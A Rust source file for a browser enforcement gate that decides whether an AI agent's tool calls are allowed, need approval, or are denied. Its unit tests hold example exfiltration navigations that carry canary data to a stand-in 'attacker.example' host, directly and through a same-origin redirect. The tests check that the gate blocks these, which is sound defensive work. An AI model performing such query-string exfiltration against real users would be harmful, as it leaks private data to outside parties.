//! Provenance (ADR-0009): clean-room Rust port guided by Miton's
//! agent specifications under the owner grant
//! (`docs/decisions/0009-miton-salvage.md`). No Miton source text
//! is reproduced here; behaviour is re-derived from the documented
//! contracts and reimplemented from scratch.
//!
//! The browser-process enforcement gate. Every tool execution
//! flows through [`EnforcementGate::authorize`]: unknown tools
//! are denied (fail-closed), inputs are schema-validated, the
//! trust×mode matrix decides allow/ask/deny, and "ask" mints a
//! parameter-bound approval (see [`crate::approval`]) that must
//! be consumed with the exact same parameters. Allowed and
//! approved executions are ledgered by digest.

use std::sync::Arc;

use serde_json::Value;

use crate::approval::{ApprovalBroker, ApprovalError, ApprovalToken};
use crate::approval_context::{summarize_approval, ApprovalSummary};
use crate::ask_budget::AskBudget;
use crate::ledger::{EgressLedger, LedgerError};
use crate::policy::{
    capability, navigation_as_egress, navigation_chain_as_egress, AgentMode, Capability,
    OriginTrust, ToolRegistry,
};
use crate::schema;
use crate::standing_grants::{StandingGrant, StandingGrantStore};

use crate::contracts::ActionKind;

/// The action kind the matrix should judge for this call (M2-27,
/// ADR 0017): normally the registered kind, except that a
/// query-bearing cross-origin navigation is judged as
/// [`ActionKind::Egress`]. Bounded to the `navigate` tool with a
/// string `url` parameter — the one seam where an agent drives a
/// URL directly — so no other tool's registered kind changes.
fn effective_kind(
    registered: ActionKind,
    params: &Value,
    current_origin: Option<&str>,
    redirect_final_url: Option<&str>,
) -> ActionKind {
    if registered == ActionKind::Navigate {
        if let Some(url) = params.get("url").and_then(Value::as_str) {
            if navigation_as_egress(url, current_origin) {
                return ActionKind::Egress;
            }
        }
        // Same-origin forwarding (M2-28, ADR 0017 recorded
        // open): the first hop may read same-origin while the
        // resolved final destination carries the payload
        // cross-origin. Judge the chain by its final hop.
        if let Some(final_url) = redirect_final_url {
            if navigation_chain_as_egress(&[final_url], current_origin) {
                return ActionKind::Egress;
            }
        }
    }
    registered
}

/// Why the gate refused or deferred a call.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum GateDecision {
    /// Execute now (read/navigation in an allowing cell).
    Allow,
    /// Human/operator approval required; present this token
    /// with its plain-language summary for display. The
    /// parameter digest is never part of the summary.
    Ask {
        token: ApprovalToken,
        reason: String,
        summary: ApprovalSummary,
    },
    /// Never execute this call as presented.
    Deny { reason: String },
}

/// Gate errors for the consumption/ledger side (authorization
/// itself is total: it always returns a [`GateDecision`]).
#[derive(Debug, Clone, PartialEq, Eq, thiserror::Error)]
pub enum GateError {
    #[error("approval rejected: {0}")]
    Approval(#[from] ApprovalError),
    #[error("ledger error: {0}")]
    Ledger(#[from] LedgerError),
}

/// One proposed tool call to authorize. Bundled so the gate
/// signature stays readable as fields are added.
pub struct AuthorizeCall<'a> {
    pub tool: &'a str,
    pub params: &'a Value,
    pub trust: OriginTrust,
    pub mode: AgentMode,
    pub grant_id: &'a str,
    /// Caller-supplied unix time (browser-process clock).
    pub now: u64,
    /// Approval lifetime in seconds when the verdict is Ask.
    pub ttl_secs: u64,
    /// Serialised origin of the page the call was proposed from,
    /// for the navigation-egress classification (M2-27, ADR
    /// 0017). `None` when no page is loaded (the harness's
    /// "fresh tab" case): a query-bearing navigation then reads
    /// cross-origin and is judged as egress.
    pub current_origin: Option<&'a str>,
    /// Resolved final URL after any redirect chain settles, for
    /// the same-origin-forwarding classification (M2-28): the
    /// browser process supplies it once redirects resolve.
    /// `None` when no chain was resolved or none occurred, in
    /// which case only the presented `url` is judged.
    pub redirect_final_url: Option<&'a str>,
}

/// Policy + registry + approvals + ledger, in the browser
/// process. MCP servers and other clients ask this gate; they
/// never hold enforcement state themselves.
pub struct EnforcementGate {
    registry: ToolRegistry,
    broker: Arc<ApprovalBroker>,
    ledger: Option<Arc<EgressLedger>>,
    ask_budget: Option<Arc<AskBudget>>,
    standing_grants: Arc<StandingGrantStore>,
}

impl EnforcementGate {
    /// A gate over `registry` with approvals issued at `now`
    /// expiring after `ttl_secs` (callers supply both).
    #[must_use]
    pub fn new(registry: ToolRegistry, broker: Arc<ApprovalBroker>) -> Self {
        Self {
            registry,
            broker,
            ledger: None,
            ask_budget: None,
            standing_grants: Arc::new(StandingGrantStore::new()),
        }
    }

    /// Attach the egress ledger (tool executions are recorded
    /// by parameter digest; the parameters themselves are not
    /// retained).
    #[must_use]
    pub fn with_ledger(mut self, ledger: Arc<EgressLedger>) -> Self {
        self.ledger = Some(ledger);
        self
    }

    /// Attach a per-bucket approval budget (M2-28): after a
    /// bucket (grant session, prompt origin, provenance tier)
    /// spends `cap` Asks, further Asks in it deny fail-closed
    /// instead of presenting another prompt. Unset by default,
    /// which preserves the pre-M2-28 unlimited behaviour.
    #[must_use]
    pub fn with_ask_budget(mut self, cap: usize) -> Self {
        self.ask_budget = Some(Arc::new(AskBudget::new(cap)));
        self
    }

    /// Attach a standing-grant store (M2-28): Ask-bypass for
    /// calls inside a remembered scope. Only consulted after
    /// the matrix speaks Ask, never in a Deny cell.
    #[must_use]
    pub fn with_standing_grants(mut self, store: Arc<StandingGrantStore>) -> Self {
        self.standing_grants = store;
        self
    }

    /// The registry this gate enforces.
    #[must_use]
    pub fn registry(&self) -> &ToolRegistry {
        &self.registry
    }

    /// The approval broker backing "ask" decisions.
    #[must_use]
    pub fn broker(&self) -> &Arc<ApprovalBroker> {
        &self.broker
    }

    /// Authorize one proposed tool call. Total function:
    /// unknown tool → Deny; schema violation → Deny; matrix
    /// Allow → Allow; matrix Ask → mint a bound approval and
    /// return it; matrix Deny → Deny. `now`/`ttl_secs` are
    /// unix seconds supplied by the caller so tests are
    /// deterministic and the browser process owns the clock.
    ///
    /// Navigation egress (M2-27, ADR 0017): a `Navigate` call
    /// whose `url` parameter is query-bearing and cross-origin
    /// from `current_origin` is judged under the Egress row of
    /// the matrix, not the Navigate row — the query string is
    /// payload leaving the user's origins, and plain
    /// navigation never loses its auto-allow. The
    /// reclassification is bounded: only the `navigate` tool
    /// with a string `url` parameter is affected, and only in
    /// the direction of asking or denying further.
    pub fn authorize(&self, call: AuthorizeCall<'_>) -> GateDecision {
        let AuthorizeCall {
            tool,
            params,
            trust,
            mode,
            grant_id,
            now,
            ttl_secs,
            current_origin,
            redirect_final_url,
        } = call;
        let Some(spec) = self.registry.get(tool) else {
            return GateDecision::Deny {
                reason: format!("unknown tool {tool:?} (fail-closed)"),
            };
        };
        if let Err(err) = schema::validate(params, &spec.input_schema) {
            return GateDecision::Deny {
                reason: format!("invalid input for {tool:?}: {err}"),
            };
        }
        let kind = effective_kind(spec.kind, params, current_origin, redirect_final_url);
        match capability(trust, mode, kind) {
            Capability::Allow => GateDecision::Allow,
            Capability::Deny => GateDecision::Deny {
                reason: format!(
                    "{:?} actions denied for {:?} content in {:?} mode",
                    kind, trust, mode
                ),
            },
            Capability::Ask => {
                // Scoped standing grant first (M2-28): a
                // remembered approval inside its boundary
                // auto-allows and spends one use, presenting no
                // prompt and consuming no budget. The matrix has
                // already spoken Ask; a grant can never turn a
                // Deny cell into an execution.
                if self
                    .standing_grants
                    .try_consume_match(tool, params, current_origin, now)
                {
                    return GateDecision::Allow;
                }
                // Ask budget (M2-28): an exhausted bucket denies
                // fail-closed — no token is minted for a prompt
                // that will not be shown.
                if let Some(budget) = &self.ask_budget {
                    let bucket = format!("{grant_id}|{}|{trust:?}", current_origin.unwrap_or(""));
                    if !budget.try_consume(&bucket) {
                        return GateDecision::Deny {
                            reason: format!(
                                "approval budget exhausted for bucket {bucket:?} \
                                 (cap {} asks); fail-closed",
                                budget.cap()
                            ),
                        };
                    }
                }
                // Sweep expired broker pendings first so
                // ungranted/abandoned tokens cannot accumulate
                // without bound (PR #85 review round 2 note).
                self.broker.sweep(now);
                let token = self
                    .broker
                    .issue(tool, params, grant_id, now.saturating_add(ttl_secs));
                GateDecision::Ask {
                    token,
                    reason: format!(
                        "{:?} action requires approval for {:?} content in {:?} mode",
                        kind, trust, mode
                    ),
                    summary: summarize_approval(tool, params, current_origin),
                }
            }
        }
    }

    /// Consume an approval token for an execution with exactly
    /// `params`, then ledger the execution digest. This is the
    /// only path from Ask to acted.
    pub fn execute_approved(
        &self,
        token: &ApprovalToken,
        params: &Value,
        now: u64,
    ) -> Result<(), GateError> {
        self.consume_approved(token, params, now)?;
        self.record_approved_execution(&token.tool, params, now)
    }

    /// Consume an approval token *without* ledgering (the
    /// caller ledgers via [`Self::record_approved_execution`]
    /// only after the effect actually ran — the ledger must
    /// never claim "complete" for an execution that then
    /// failed; PR #85 review blocker 3).
    pub fn consume_approved(
        &self,
        token: &ApprovalToken,
        params: &Value,
        now: u64,
    ) -> Result<(), GateError> {
        self.broker.consume(token, &token.tool, params, now)?;
        Ok(())
    }

    /// Ledger one approved execution that has completed.
    pub fn record_approved_execution(
        &self,
        tool: &str,
        params: &Value,
        now: u64,
    ) -> Result<(), GateError> {
        self.record_execution("tool_execution_approved", tool, params, "complete", now)
    }

    /// Ledger one approved execution that has completed,
    /// recording the [`OriginTrust`] the call was actually
    /// judged at (M3-20, ADR 0036). The ledger entry shape is
    /// unchanged — the trust rides in the outcome string
    /// (`complete:trust=Trusted`), which the entry hash covers,
    /// so the recorded tier is tamper-evident alongside the
    /// parameter digest. Callers that derive trust per call
    /// (the MCP bridge) use this form; [`Self::execute_approved`]
    /// keeps the legacy outcome for its existing callers.
    pub fn record_approved_execution_with_trust(
        &self,
        tool: &str,
        params: &Value,
        trust: OriginTrust,
        now: u64,
    ) -> Result<(), GateError> {
        self.record_execution(
            "tool_execution_approved",
            tool,
            params,
            &format!("complete:trust={trust:?}"),
            now,
        )
    }

    /// Ledger an auto-allowed execution (reads/navigation).
    pub fn record_allowed(&self, tool: &str, params: &Value, now: u64) -> Result<(), GateError> {
        self.record_execution("tool_execution_allowed", tool, params, "complete", now)
    }

    /// Ledger an auto-allowed execution, recording the
    /// [`OriginTrust`] the call was actually judged at
    /// (M3-20, ADR 0036); see
    /// [`Self::record_approved_execution_with_trust`] for the
    /// outcome encoding.
    pub fn record_allowed_with_trust(
        &self,
        tool: &str,
        params: &Value,
        trust: OriginTrust,
        now: u64,
    ) -> Result<(), GateError> {
        self.record_execution(
            "tool_execution_allowed",
            tool,
            params,
            &format!("complete:trust={trust:?}"),
            now,
        )
    }

    /// Shared ledger append for completed executions: the
    /// parameter digest only, under `kind`, against `tool` as
    /// subject and the caller-shaped `outcome`.
    fn record_execution(
        &self,
        kind: &str,
        tool: &str,
        params: &Value,
        outcome: &str,
        now: u64,
    ) -> Result<(), GateError> {
        if let Some(ledger) = &self.ledger {
            let digest = crate::approval::canonical_json(params);
            ledger.append_at(kind, tool, digest.as_bytes(), outcome, now)?;
        }
        Ok(())
    }

    /// Generalise one executed approval into a scoped standing
    /// grant (M2-28): the operator's explicit "remember this"
    /// after [`Self::execute_approved`] succeeded. Scope is
    /// tool + destination + param constraint, expiring at
    /// `now + ttl_secs`, good for `max_uses` auto-allowed
    /// executions. Returns the minted grant.
    pub fn remember_approved(
        &self,
        tool: &str,
        params: &Value,
        current_origin: Option<&str>,
        now: u64,
        ttl_secs: u64,
        max_uses: u32,
    ) -> StandingGrant {
        self.standing_grants
            .grant(tool, params, current_origin, now, ttl_secs, max_uses)
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::contracts::{ActionKind, ToolSpec};
    use serde_json::json;

    #[allow(clippy::too_many_arguments)]
    fn authorize(
        gate: &EnforcementGate,
        tool: &str,
        params: &Value,
        trust: OriginTrust,
        mode: AgentMode,
        grant_id: &str,
        now: u64,
        ttl_secs: u64,
    ) -> GateDecision {
        gate.authorize(AuthorizeCall {
            tool,
            params,
            trust,
            mode,
            grant_id,
            now,
            ttl_secs,
            current_origin: None,
            redirect_final_url: None,
        })
    }

    #[allow(clippy::too_many_arguments)]
    fn authorize_from(
        gate: &EnforcementGate,
        tool: &str,
        params: &Value,
        trust: OriginTrust,
        mode: AgentMode,
        grant_id: &str,
        now: u64,
        ttl_secs: u64,
        current_origin: Option<&str>,
    ) -> GateDecision {
        gate.authorize(AuthorizeCall {
            tool,
            params,
            trust,
            mode,
            grant_id,
            now,
            ttl_secs,
            current_origin,
            redirect_final_url: None,
        })
    }

    fn gate() -> EnforcementGate {
        let mut registry = ToolRegistry::new();
        registry
            .register(ToolSpec {
                name: "navigate".to_string(),
                description: "Load a URL".to_string(),
                input_schema: json!({
                    "type": "object",
                    "required": ["url"],
                    "properties": {"url": {"type": "string"}},
                    "additionalProperties": false
                }),
                kind: ActionKind::Navigate,
            })
            .expect("register navigate");
        registry
            .register(ToolSpec {
                name: "click".to_string(),
                description: "Click an element".to_string(),
                input_schema: json!({
                    "type": "object",
                    "required": ["selector"],
                    "properties": {"selector": {"type": "string"}}
                }),
                kind: ActionKind::Mutating,
            })
            .expect("register click");
        EnforcementGate::new(registry, Arc::new(ApprovalBroker::new()))
    }

    #[test]
    fn unknown_and_invalid_calls_are_denied() {
        let gate = gate();
        let unknown = authorize(
            &gate,
            "eval",
            &json!({}),
            OriginTrust::Trusted,
            AgentMode::Act,
            "g",
            100,
            60,
        );
        assert!(matches!(unknown, GateDecision::Deny { .. }));
        let invalid = authorize(
            &gate,
            "navigate",
            &json!({"onclick": "steal()"}),
            OriginTrust::Trusted,
            AgentMode::Act,
            "g",
            100,
            60,
        );
        assert!(matches!(invalid, GateDecision::Deny { .. }));
    }

    #[test]
    fn reads_allow_and_mutating_asks_with_bound_token() {
        let gate = gate();
        let read = authorize(
            &gate,
            "navigate",
            &json!({"url": "https://example.org"}),
            OriginTrust::Untrusted,
            AgentMode::Observe,
            "g",
            100,
            60,
        );
        assert_eq!(read, GateDecision::Allow);

        let ask = authorize(
            &gate,
            "click",
            &json!({"selector": "#buy"}),
            OriginTrust::Trusted,
            AgentMode::Act,
            "grant-7",
            100,
            60,
        );
        let GateDecision::Ask { token, .. } = ask else {
            panic!("mutating in Act must ask, got {ask:?}");
        };
        assert_eq!(token.expires_at, 160);
        assert_eq!(token.grant_id, "grant-7");
        gate.execute_approved(&token, &json!({"selector": "#buy"}), 120)
            .expect("approved execution");
        // Replay and param-tamper both fail.
        assert!(gate
            .execute_approved(&token, &json!({"selector": "#buy"}), 120)
            .is_err());
        let ask2 = authorize(
            &gate,
            "click",
            &json!({"selector": "#buy"}),
            OriginTrust::Trusted,
            AgentMode::Act,
            "grant-7",
            100,
            60,
        );
        let GateDecision::Ask { token: token2, .. } = ask2 else {
            panic!("second ask");
        };
        assert!(gate
            .execute_approved(&token2, &json!({"selector": "#delete"}), 120)
            .is_err());
    }

    #[test]
    fn untrusted_mutating_is_denied_even_in_act_mode() {
        let gate = gate();
        let decision = authorize(
            &gate,
            "click",
            &json!({"selector": "#buy"}),
            OriginTrust::Untrusted,
            AgentMode::Act,
            "g",
            100,
            60,
        );
        assert!(matches!(decision, GateDecision::Deny { .. }));
    }

    #[test]
    fn query_bearing_cross_origin_navigation_is_egress_class() {
        let gate = gate();
        let attack = json!({
            "url": "https://attacker.example/collect?data=CANARY-MAIL-9f27c1-do-not-exfiltrate&n=4"
        });
        // Untrusted content: egress denies (the M2-22 residual).
        let denied = authorize_from(
            &gate,
            "navigate",
            &attack,
            OriginTrust::Untrusted,
            AgentMode::Act,
            "g",
            100,
            60,
            Some("https://mail.example.org"),
        );
        assert!(
            matches!(&denied, GateDecision::Deny { reason } if reason.contains("Egress")),
            "{denied:?}"
        );
        // Trusted content: egress asks with a bound token.
        let ask = authorize_from(
            &gate,
            "navigate",
            &attack,
            OriginTrust::Trusted,
            AgentMode::Act,
            "grant-nav",
            100,
            60,
            Some("https://mail.example.org"),
        );
        let GateDecision::Ask { token, reason, .. } = &ask else {
            panic!("trusted query-bearing navigation must ask, got {ask:?}");
        };
        assert!(reason.contains("Egress"), "{reason}");
        gate.execute_approved(token, &attack, 120)
            .expect("approved navigation executes");
        // Observe mode still denies egress-class navigation.
        let observed = authorize_from(
            &gate,
            "navigate",
            &attack,
            OriginTrust::Trusted,
            AgentMode::Observe,
            "g",
            100,
            60,
            Some("https://mail.example.org"),
        );
        assert!(matches!(observed, GateDecision::Deny { .. }));
        // A fresh tab (no current origin) reads cross-origin and
        // therefore egress-class.
        let fresh = authorize(
            &gate,
            "navigate",
            &attack,
            OriginTrust::Untrusted,
            AgentMode::Act,
            "g",
            100,
            60,
        );
        assert!(matches!(fresh, GateDecision::Deny { .. }));
    }

    #[test]
    fn plain_and_same_origin_navigation_stay_auto_allowed() {
        let gate = gate();
        // Plain cross-origin navigation: allowed everywhere,
        // the observe-mode baseline is untouched.
        for trust in [
            OriginTrust::Trusted,
            OriginTrust::Unverified,
            OriginTrust::Untrusted,
        ] {
            let decision = authorize_from(
                &gate,
                "navigate",
                &json!({"url": "https://shop.example.org/"}),
                trust,
                AgentMode::Observe,
                "g",
                100,
                60,
                Some("https://mail.example.org"),
            );
            assert_eq!(decision, GateDecision::Allow, "{trust:?}");
        }
        // Same-origin query-bearing navigation: still plain.
        let same_origin = authorize_from(
            &gate,
            "navigate",
            &json!({"url": "https://shop.example.org/search?q=widget"}),
            OriginTrust::Untrusted,
            AgentMode::Observe,
            "g",
            100,
            60,
            Some("https://shop.example.org"),
        );
        assert_eq!(same_origin, GateDecision::Allow);
        // Fragment-only payload is never egress-class.
        let fragment = authorize_from(
            &gate,
            "navigate",
            &json!({"url": "https://attacker.example/page#CANARY-MAIL-x"}),
            OriginTrust::Untrusted,
            AgentMode::Act,
            "g",
            100,
            60,
            None,
        );
        assert_eq!(fragment, GateDecision::Allow);
    }

    #[test]
    fn approved_executions_are_ledgered_by_digest() {
        let dir = std::env::temp_dir().join(format!("spiral-gate-test-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).expect("temp dir");
        let ledger = Arc::new(EgressLedger::open(dir.join("ledger.jsonl")).expect("open ledger"));
        let mut registry = ToolRegistry::new();
        registry
            .register(ToolSpec {
                name: "click".to_string(),
                description: "Click".to_string(),
                input_schema: json!({"type": "object"}),
                kind: ActionKind::Mutating,
            })
            .expect("register");
        let gate = EnforcementGate::new(registry, Arc::new(ApprovalBroker::new()))
            .with_ledger(ledger.clone());
        let ask = authorize(
            &gate,
            "click",
            &json!({"selector": "#public-button-with-long-name"}),
            OriginTrust::Trusted,
            AgentMode::Act,
            "g",
            100,
            60,
        );
        let GateDecision::Ask { token, .. } = ask else {
            panic!("ask expected");
        };
        gate.execute_approved(
            &token,
            &json!({"selector": "#public-button-with-long-name"}),
            110,
        )
        .expect("execute");
        assert_eq!(ledger.verify().expect("verify"), 1);
        let raw = std::fs::read_to_string(dir.join("ledger.jsonl")).expect("read ledger");
        assert!(!raw.contains("#public-button-with-long-name"));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn trust_recording_variants_ledger_the_used_trust_in_the_outcome() {
        let dir =
            std::env::temp_dir().join(format!("spiral-gate-trust-test-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).expect("temp dir");
        let ledger = Arc::new(EgressLedger::open(dir.join("ledger.jsonl")).expect("open ledger"));
        let mut registry = ToolRegistry::new();
        registry
            .register(ToolSpec {
                name: "click".to_string(),
                description: "Click".to_string(),
                input_schema: json!({"type": "object"}),
                kind: ActionKind::Mutating,
            })
            .expect("register");
        let gate = EnforcementGate::new(registry, Arc::new(ApprovalBroker::new()))
            .with_ledger(ledger.clone());
        let params = json!({"selector": "#public-button-with-long-name"});
        gate.record_allowed_with_trust("click", &params, OriginTrust::Untrusted, 100)
            .expect("record allowed");
        let ask = authorize(
            &gate,
            "click",
            &params,
            OriginTrust::Trusted,
            AgentMode::Act,
            "g",
            100,
            60,
        );
        let GateDecision::Ask { token, .. } = ask else {
            panic!("ask expected");
        };
        gate.consume_approved(&token, &params, 110)
            .expect("consume");
        gate.record_approved_execution_with_trust("click", &params, OriginTrust::Trusted, 110)
            .expect("record approved");
        // Legacy recordings keep the plain outcome.
        gate.record_allowed("click", &params, 120)
            .expect("record legacy allowed");
        assert_eq!(ledger.verify().expect("verify"), 3);
        let entries = ledger.entries().expect("entries");
        assert_eq!(entries[0].outcome, "complete:trust=Untrusted");
        assert_eq!(entries[1].outcome, "complete:trust=Trusted");
        assert_eq!(entries[2].outcome, "complete");
        assert_eq!(entries[0].kind, "tool_execution_allowed");
        assert_eq!(entries[1].kind, "tool_execution_approved");
        assert!(
            entries.iter().all(|entry| entry.subject == "click"),
            "subject stays the tool name: {entries:?}"
        );
        let raw = std::fs::read_to_string(dir.join("ledger.jsonl")).expect("read ledger");
        assert!(!raw.contains("#public-button-with-long-name"));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn ask_carries_plain_language_summary_without_digest() {
        let gate = gate();
        let params = json!({"selector": "#buy"});
        let ask = authorize_from(
            &gate,
            "click",
            &params,
            OriginTrust::Trusted,
            AgentMode::Act,
            "g",
            100,
            60,
            Some("https://mail.example.org"),
        );
        let GateDecision::Ask { token, summary, .. } = &ask else {
            panic!("mutating in Act must ask, got {ask:?}");
        };
        let rendered = summary.render();
        assert!(rendered.contains("Click an element"), "{rendered}");
        assert!(rendered.contains("mail.example.org"), "{rendered}");
        assert!(rendered.contains("#buy"), "{rendered}");
        assert!(
            !rendered.contains(&token.params_sha256),
            "digest must not be displayed: {rendered}"
        );
        assert!(!rendered.contains(&token.hash), "{rendered}");
    }

    #[test]
    fn ask_budget_denies_fail_closed_after_the_cap() {
        let gate = gate().with_ask_budget(1);
        let params = json!({"selector": "#buy"});
        let first = authorize(
            &gate,
            "click",
            &params,
            OriginTrust::Trusted,
            AgentMode::Act,
            "grant-nav",
            100,
            60,
        );
        assert!(matches!(first, GateDecision::Ask { .. }), "{first:?}");
        let second = authorize(
            &gate,
            "click",
            &params,
            OriginTrust::Trusted,
            AgentMode::Act,
            "grant-nav",
            100,
            60,
        );
        assert!(
            matches!(&second, GateDecision::Deny { reason } if reason.contains("budget exhausted")),
            "{second:?}"
        );
        // A different provenance tier is a different bucket.
        let other_tier = authorize(
            &gate,
            "click",
            &params,
            OriginTrust::Unverified,
            AgentMode::Act,
            "grant-nav",
            100,
            60,
        );
        assert!(
            matches!(other_tier, GateDecision::Ask { .. }),
            "{other_tier:?}"
        );
    }

    #[test]
    fn standing_grant_auto_allows_inside_scope_and_reasks_outside() {
        let gate = gate();
        let params = json!({"selector": "#buy"});
        let origin = Some("https://mail.example.org");
        let ask = authorize_from(
            &gate,
            "click",
            &params,
            OriginTrust::Trusted,
            AgentMode::Act,
            "g",
            100,
            60,
            origin,
        );
        let GateDecision::Ask { token, .. } = ask else {
            panic!("first call must ask");
        };
        gate.execute_approved(&token, &params, 110)
            .expect("approved execution");
        let grant = gate.remember_approved("click", &params, origin, 110, 60, 1);
        assert_eq!(grant.uses_left, 1);
        // Inside scope: auto-allowed, one use spent.
        let inside = authorize_from(
            &gate,
            "click",
            &params,
            OriginTrust::Trusted,
            AgentMode::Act,
            "g",
            120,
            60,
            origin,
        );
        assert_eq!(inside, GateDecision::Allow);
        // Outside scope (different selector): asks again.
        let outside = authorize_from(
            &gate,
            "click",
            &json!({"selector": "#delete-account"}),
            OriginTrust::Trusted,
            AgentMode::Act,
            "g",
            120,
            60,
            origin,
        );
        assert!(matches!(outside, GateDecision::Ask { .. }), "{outside:?}");
        // Use cap spent: the original call asks again.
        let spent = authorize_from(
            &gate,
            "click",
            &params,
            OriginTrust::Trusted,
            AgentMode::Act,
            "g",
            120,
            60,
            origin,
        );
        assert!(matches!(spent, GateDecision::Ask { .. }), "{spent:?}");
    }

    #[test]
    fn standing_grant_never_overrides_a_deny_cell() {
        let gate = gate();
        let params = json!({"selector": "#buy"});
        gate.remember_approved(
            "click",
            &params,
            Some("https://mail.example.org"),
            100,
            600,
            5,
        );
        // Untrusted mutating denies in the matrix; a live grant
        // must not resurrect it.
        let denied = authorize_from(
            &gate,
            "click",
            &params,
            OriginTrust::Untrusted,
            AgentMode::Act,
            "g",
            110,
            60,
            Some("https://mail.example.org"),
        );
        assert!(matches!(denied, GateDecision::Deny { .. }), "{denied:?}");
    }

    #[test]
    fn redirect_final_destination_is_judged_as_egress() {
        let gate = gate();
        let redirector = json!({
            "url": "https://mail.example.org/redirect?to=https://attacker.example/collect?data=CANARY-MAIL-x"
        });
        let authorize_chain = |trust: OriginTrust, final_url: Option<&str>| {
            gate.authorize(AuthorizeCall {
                tool: "navigate",
                params: &redirector,
                trust,
                mode: AgentMode::Act,
                grant_id: "g",
                now: 100,
                ttl_secs: 60,
                current_origin: Some("https://mail.example.org"),
                redirect_final_url: final_url,
            })
        };
        // Same-origin first hop alone stays plain navigation.
        assert_eq!(
            authorize_chain(OriginTrust::Untrusted, None),
            GateDecision::Allow
        );
        // Final hop carrying the canary cross-origin: egress —
        // denied for untrusted content.
        let denied = authorize_chain(
            OriginTrust::Untrusted,
            Some("https://attacker.example/collect?data=CANARY-MAIL-x"),
        );
        assert!(
            matches!(&denied, GateDecision::Deny { reason } if reason.contains("Egress")),
            "{denied:?}"
        );
        // Trusted content asks instead, with a bound token.
        let ask = authorize_chain(
            OriginTrust::Trusted,
            Some("https://attacker.example/collect?data=CANARY-MAIL-x"),
        );
        assert!(matches!(ask, GateDecision::Ask { .. }), "{ask:?}");
        // Benign finals stay plain: query-free cross-origin and
        // same-origin query-bearing both allow unaided.
        assert_eq!(
            authorize_chain(OriginTrust::Untrusted, Some("https://shop.example.org/")),
            GateDecision::Allow
        );
        assert_eq!(
            authorize_chain(
                OriginTrust::Untrusted,
                Some("https://mail.example.org/search?q=widget")
            ),
            GateDecision::Allow
        );
    }
}
